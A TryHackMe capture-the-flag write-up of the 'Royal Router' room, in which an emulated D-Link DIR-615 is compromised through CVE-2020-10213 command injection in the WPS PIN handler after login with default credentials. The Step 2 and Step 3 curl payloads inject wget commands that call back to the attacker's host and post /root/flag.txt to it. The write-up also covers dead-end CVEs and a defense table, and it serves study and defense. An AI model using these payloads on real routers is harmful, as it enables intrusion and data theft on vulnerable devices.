---
tags:
  - CTF
  - TryHackMe
  - writeup
  - iot
  - command-injection
  - dlink
  - dir-615
  - wps
  - cve-2020-10213
  - mips
  - firmware-emulation
difficulty: Hard
platform: TryHackMe
date: 2026-04-26
status: Pwned ✅
flags:
  flag: THM{EXFILTRATING_A_MIPS_ROUTER}
---

# Royal Router — TryHackMe

## Summary

Royal Router is a Hard-rated IoT room emulating a D-Link DIR-615 (hardware C2, firmware 3.03WW) under MIPS firmware emulation. The intended exploitation path is CVE-2020-10213, an authenticated command injection in `set_sta_enrollee_pin.cgi` reachable via the WPS "Add Wireless Device" workflow at `do_wps.asp`. Default credentials (`admin` / blank) are unrotated, so the only barrier to RCE is identifying which of the firmware's three documented CVEs actually yields a working shell. Two superficially plausible CVEs (CVE-2021-37388 BOF in `ping_response.cgi`, CVE-2019-13561 command injection in `ntp_sync.cgi`) accept input but do not produce clean RCE on this build, making them documented dead ends. The flag `THM{EXFILTRATING_A_MIPS_ROUTER}` is retrieved from `/root/flag.txt` after injecting a callback through the WPS PIN parameter.

---

## Flags

| Flag | Value |
|---|---|
| Room flag | `THM{EXFILTRATING_A_MIPS_ROUTER}` |

---

## Enumeration

```bash
# /etc/hosts entry
echo "<TARGET_IP>  royal.thm" | sudo tee -a /etc/hosts

# Initial nmap
nmap -sV -p- --min-rate 5000 -T4 <TARGET_IP>
# Open: 80/tcp http (D-Link httpd, embedded)
# Plus several tcpwrapped ports observed during recon (artifact of MIPS emulation)
```

Banner from the login page identifies the target unambiguously:

```bash
curl -s "http://<TARGET_IP>/" | grep -oE 'Hardware Version: [A-Z0-9]+|Firmware Version: [A-Z0-9.]+'
# Hardware Version: C2
# Firmware Version: 3.03WW
```

> [!note]
> **Identify the firmware build before picking a CVE.** D-Link DIR-615 has at least four major hardware revisions (A, B, C, E) with substantially different firmware codebases. CVEs published against one revision rarely apply cleanly to the others. The hardware and firmware version strings are exposed in the login page HTML — always grep them before assuming a CVE applies.

CVE landscape for DIR-615 C2 / 3.03WW (three relevant entries):

| CVE | Endpoint | Parameter | Type | Outcome |
|---|---|---|---|---|
| CVE-2021-37388 | `ping_response.cgi` | `ping_ipaddr` | Buffer overflow | Dead end (see below) |
| CVE-2019-13561 | `ntp_sync.cgi` | `ntp_server` | Command injection | Dead end on this build (see below) |
| CVE-2020-10213 | `set_sta_enrollee_pin.cgi` | `set_sta_enrollee_pin` | Command injection | **Working path** |

---

## Step 1 — Authenticate with default credentials

The DIR-615 ships with `admin` and a blank password, which TryHackMe leaves unrotated.

```bash
TARGET=<TARGET_IP>

# login_n / login_name are base64 of the username, login_pass is base64 of the password (blank here)
curl -s -X POST "http://$TARGET/login.cgi" \
  -d "report_method=&report_uri=&log_pass=&login_n=YWRtaW4=&login_name=YWRtaW4=&login_pass=" \
  -L -o login_resp.html -w "HTTP %{http_code}\n"

# Successful login redirects to index.asp
grep -oE "redirect.*'[^']*'" login_resp.html
# Expected: redirect.*'index.asp'

# Confirm authenticated session by hitting an admin-only page
curl -s "http://$TARGET/tools_admin.asp" -o /dev/null -w "Admin: HTTP %{http_code} | size=%{size_download}\n"
# Expected: HTTP 200 | ~31195 bytes (full admin page = authed)
# A ~5659 byte response = login page = NOT authed
```

> [!tip]
> **D-Link login uses base64-encoded form fields, not Authorization headers.** `login_n` and `login_name` are both required and both contain the same base64 username. The `login_pass` field is the base64-encoded password (empty string base64-encodes to empty, which is fine for the default blank password). The session is IP-bound, so a VPN reconnect invalidates the session and requires re-auth.

---

## Step 2 — CVE-2020-10213: Reach the vulnerable WPS handler

The vulnerability lives in `set_sta_enrollee_pin.cgi`, which is reached through the **Wireless Settings → Add Wireless Device with WPS** workflow. The PIN field passes user input into a `system()`-class call without sanitization.

Browser path to discover the request shape:

1. Login as `admin` (blank password)
2. Navigate to **Setup** → **Wireless Settings** → scroll to **Add Wireless Device with WPS**
3. Click **Next**, select **PIN** method, enter `12345670`, click **Connect**
4. Burp captures the resulting `POST /set_sta_enrollee_pin.cgi`

Once the request shape is known, replay it directly with curl:

```bash
TARGET=<TARGET_IP>
LHOST=<YOUR_IP>

# Start a listener for the callback BEFORE firing the payload
sudo python3 -m http.server 8080 2>&1 | tee http.log &

# The vulnerable parameter is set_sta_enrollee_pin
# Inject after the PIN with a shell metachar
curl -s --max-time 20 -X POST "http://$TARGET/set_sta_enrollee_pin.cgi" \
  --data-urlencode "html_response_page=do_wps.asp" \
  --data-urlencode "html_response_return_page=do_wps.asp" \
  --data-urlencode "set_sta_enrollee_pin=12345670;wget http://${LHOST}:8080/win" \
  -o /dev/null -w "HTTP %{http_code} | time=%{time_total}s\n"

sleep 3
grep '"GET /win' http.log
# Callback = RCE confirmed
```

> [!important]
> **Fire the callback proof BEFORE the real payload.** A callback to your listener confirms shell-out is happening. Don't skip this step and go straight to a reverse shell — if the shell call doesn't fire, you'll burn cycles debugging the wrong layer of the chain. The callback proof is one HTTP GET on your listener log, takes 30 seconds, and disambiguates "exploit doesn't work" from "shell payload is wrong."

---

## Step 3 — Exfiltrate the flag

Two viable approaches once RCE is confirmed.

### Approach A — Direct HTTP exfil (fastest)

Have the router POST the flag contents to a webhook on your listener:

```bash
TARGET=<TARGET_IP>
LHOST=<YOUR_IP>

curl -s --max-time 20 -X POST "http://$TARGET/set_sta_enrollee_pin.cgi" \
  --data-urlencode "html_response_page=do_wps.asp" \
  --data-urlencode "html_response_return_page=do_wps.asp" \
  --data-urlencode "set_sta_enrollee_pin=12345670;wget --post-file=/root/flag.txt http://${LHOST}:8080/flag" \
  -o /dev/null -w "HTTP %{http_code}\n"

# Or simpler with GET-based exfil if the busybox wget supports it:
# set_sta_enrollee_pin=12345670;wget http://${LHOST}:8080/$(cat /root/flag.txt | tr -d '\n')
```

The flag arrives on your Python listener log:

```
"GET /flag" or "POST /flag" with the body containing THM{EXFILTRATING_A_MIPS_ROUTER}
```

### Approach B — Stage flag to webroot, fetch via HTTP

If outbound from the router is filtered:

```bash
# Copy flag into a web-readable location
curl -s --max-time 20 -X POST "http://$TARGET/set_sta_enrollee_pin.cgi" \
  --data-urlencode "html_response_page=do_wps.asp" \
  --data-urlencode "html_response_return_page=do_wps.asp" \
  --data-urlencode "set_sta_enrollee_pin=12345670;cp /root/flag.txt /var/www/flag.txt"

# Then GET it from the router's own httpd
curl -s "http://$TARGET/flag.txt"
# THM{EXFILTRATING_A_MIPS_ROUTER}
```

> [!tip]
> **When in doubt about what binaries the firmware has, stage to webroot first.** Busybox builds vary wildly. Some have `wget`, some have only `nc`, some have neither. The router's own httpd is guaranteed to be running and serving — copying the flag into the webroot and fetching it back uses only `cp` (which is always present) plus the running web server. Most reliable exfil path on stripped-down embedded targets.

---

## Attack Chain Summary

```
Recon → DIR-615 C2 / 3.03WW identified from login page banner
  → Three documented CVEs enumerated
  → Default creds (admin / blank) confirmed unrotated
  → Login establishes IP-bound session
  → Wireless Settings → Add WPS → PIN flow surfaces set_sta_enrollee_pin.cgi
  → CVE-2020-10213: command injection via "12345670;<cmd>"
  → Callback to attacker listener confirms RCE
  → cat /root/flag.txt exfil → THM{EXFILTRATING_A_MIPS_ROUTER}
```

---

## Dead Ends

These were tested in this engagement and documented here for re-runs and forensic reference. All three are documented CVEs against this exact firmware, but only CVE-2020-10213 yields clean RCE on the TryHackMe build.

| Approach | Endpoint | Why It Failed |
|---|---|---|
| CVE-2021-37388 BOF | `ping_response.cgi` | CGI accepts `ping_ipaddr` input (responds 135-byte redirect on any value, even invalid junk like `zzzzz`) but does not invoke a shell at apply time. No metachar from `;`, `\|`, `&`, `$()`, backtick, `\n`, `\|\|`, or quote-breakout variants triggered a callback. The published PoC notes "might even gain remote code execution" — meaning the BOF crashes the webserver but does not achieve clean RCE. |
| CVE-2019-13561 cmd injection | `ntp_sync.cgi` | The CGI **does** fire a shell-out: pointing `ntp_server` at the attacker's tun0 IP and packet-capturing reveals an immediate NTPv3 client packet from the router to the attacker's UDP/123. So shell-out is happening. However, none of `;`, `\|`, `&`, `$()`, backtick, `\n`, `\|\|`, `&&`, or quote-breakout payloads in the `ntp_server` field produced a second command callback. The value reaches `ntpclient` (or equivalent) as a single literal `argv` element, not via a shell that interprets metachars. |
| Stored hostname injection | `apply.cgi` (`hostname` field) | Filter map: backticks and `\|\|` are stripped server-side before NVRAM write; `;`, `\|`, `&`, `$()`, `\n` all pass through and persist literally. However, the field is never consumed by a shell — neither at apply time, nor after reboot. Pure NVRAM storage with no downstream exec. |

> [!warning]
> **NVRAM storage CGIs vs immediate-action CGIs are different injection beasts.** On D-Link firmware, `apply.cgi` writes form fields to NVRAM and is structurally not a shell-out target — it just persists the bytes. The interesting CGIs are the `*_response.cgi` and immediate-action endpoints (`*_sync.cgi`, `set_*.cgi`) that take a value and shell out *right now*. Don't waste cycles fuzzing NVRAM-storage endpoints; identify which CGIs are immediate-action and focus there.

> [!warning]
> **Don't conflate documented CVEs with working exploits.** All three CVEs above are real, published, and CVSS-scored against DIR-615 C2 3.03WW. Two of them do not produce shell access on this firmware build despite the published references. Always validate the exploit chain end-to-end (callback proof) before committing to a CVE; don't reason from the advisory text alone.

---

## Operational Lessons

> [!warning]
> **The DIR-615 firmware emulation is fragile under iterative probing.** The httpd is single-threaded; long-running CGI handlers (especially ntp_sync.cgi, which can block 25-30 seconds on NTP timeout) tie up worker threads. Firing six metachar variants in a tight loop can exhaust the worker pool and wedge the box, requiring a TryHackMe machine restart. Pace single-shot probes with a 5-second sleep and a `curl --max-time 5 http://$TARGET/index.asp` health check between attempts.

> [!important]
> **Single-shot probes only against fragile embedded targets.** Batch-style metachar enumeration (the for-loop pattern that works fine against modern web apps) is a fast way to wedge old single-threaded httpds. One probe, observe, decide, next probe. Adds 30 seconds total per session, prevents the 5-minute machine restart cycle.

> [!note]
> **Sessions on D-Link httpd are IP-bound.** A VPN reconnect or IP rotation kills the session and requires re-auth via `login.cgi`. Worth automating: if a request returns the login redirect HTML (~5659 bytes), drop in a re-auth POST before the next exploit step rather than failing silently.

---

## Key Concepts

**Command injection in embedded CGI handlers.** Old embedded firmwares (2009-2012 era D-Link, TP-Link, Netgear) commonly build shell commands via `sprintf(buf, "ntpclient -h %s", user_input)` followed by `system(buf)`. Any shell metacharacter in `user_input` parses as a command separator in `/bin/sh`. The injection point is wherever the value flows into a `system()`-class call — *not* wherever the value gets stored. NVRAM storage paths (like `apply.cgi`) typically don't shell out and are not injection targets. The CGIs to fuzz are the ones whose names suggest immediate action: `*_sync.cgi`, `*_response.cgi`, `do_*.cgi`, `set_*.cgi`.

**WPS as an attack surface.** Wi-Fi Protected Setup is a configuration protocol, but on routers it's also a code path that takes user input (the PIN) and passes it to a backend service (typically `wpa_cli` or `hostapd`) via a CGI shell-out. The PIN is supposed to be 8 digits, but old firmware doesn't validate format before passing the value to `system()`. CVE-2020-10213 is exactly this pattern: the `set_sta_enrollee_pin` value should be 8 numeric chars, but the CGI happily passes `12345670;arbitrary_command` to the shell.

**Distinguishing "shell-out happens" from "metachar parses".** Just because a CGI returns HTTP 200 doesn't mean your injection fired. Just because the CGI shells out doesn't mean it shells out via a path that respects metachars (it might `execve` directly with tokenized argv). The diagnostic that disambiguates these is a packet capture during a benign payload pointed at your own listener — if you see the upstream connection from the router to your IP, shell-out is happening. If you then add a metachar tail and *don't* see a callback, the shell-out path doesn't go through `/bin/sh -c`. This was the key forensic finding on `ntp_sync.cgi` in this engagement.

**Default credentials in 2026.** TryHackMe's emulation is faithful to the original firmware behavior. The DIR-615 from 2009 ships with `admin` and a blank password. ISPs that deployed these en masse rarely changed the default. CVE pre-conditions like "authenticated attacker" are essentially zero-cost when the auth is `admin:`.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Forced password change on first login | Eliminates the unauthenticated→authenticated transition for default creds |
| Input validation on WPS PIN (8 numeric chars, no metachars) | Closes CVE-2020-10213 directly |
| `execve` with tokenized argv instead of `system(sprintf(...))` | Eliminates the shell metachar parse step entirely; any "injection" becomes a literal argument |
| Web Application Firewall in front of the management interface | Detect/block requests with shell metachars in `set_sta_enrollee_pin` |
| Network segmentation: management interface unreachable from WAN | Limits blast radius even if RCE succeeds |
| Firmware update beyond 3.03WW (or replacement with OpenWRT/DD-WRT) | Vendor patches may close some CVEs; modern firmware uses safer command construction |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Initial port and service enumeration |
| `curl` | All HTTP requests (login, exploitation, exfil); `--data-urlencode` for safe metachar transport |
| `python3 -m http.server` | Callback listener for RCE confirmation and HTTP-based exfil |
| `tcpdump` | Packet capture to confirm shell-out is actually firing (NTPv3 callback proof) |
| Burp Suite | Capture the WPS form submission to discover request shape |
| `binwalk` + `ghidra` | (Optional) Reverse the firmware to confirm exact `system()` call paths in `httpd` |

---

## Lessons Learned

1. **Validate CVEs end-to-end before committing time.** Three documented CVEs against this firmware, only one yielded clean RCE on the emulation. Read the actual PoC (not just the advisory description) and run the callback proof before assuming a CVE is exploitable on the target build.

2. **NVRAM-storage CGIs are not injection targets.** If a CGI's job is to write a form value to persistent config, the value almost certainly isn't passed to a shell at apply time. Save fuzzing cycles for `*_sync.cgi`, `*_response.cgi`, `do_*.cgi`, and `set_*.cgi` patterns.

3. **Pace probes against embedded targets.** Modern web app pen-test rhythm (batch enumeration, parallel requests) wedges old single-threaded httpds. Single-shot, paced, with health checks between requests. The time saved on a restart cycle (5+ minutes) dwarfs the time spent on pacing.

4. **Packet capture disambiguates "exploit failed" from "callback channel broken".** If the HTTP response is ambiguous, watch the wire. Seeing an outbound NTPv3 packet from the router during an `ntp_sync.cgi` test conclusively proved shell-out was firing — that finding alone reframed the rest of the investigation.

5. **Sessions in old firmware are IP-bound.** If your VPN flaps or your tun0 IP changes, you lose your authenticated session immediately. Build the re-auth step into the exploitation script as a precondition rather than failing silently mid-chain.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port and service enumeration |
| `curl` | HTTP requests with `--data-urlencode` for metachar-safe payloads |
| `python3 -m http.server` | Callback listener for RCE proof and exfil |
| `tcpdump` | Wire-level confirmation of shell-out behavior |
| `nc` | TCP probe for telnetd backdoor / shell binding tests |
| Burp Suite | Capture the legitimate WPS form submission |
| `binwalk` | (Optional) Firmware extraction for static analysis |

---

*TryHackMe — Royal Router | Pwned*
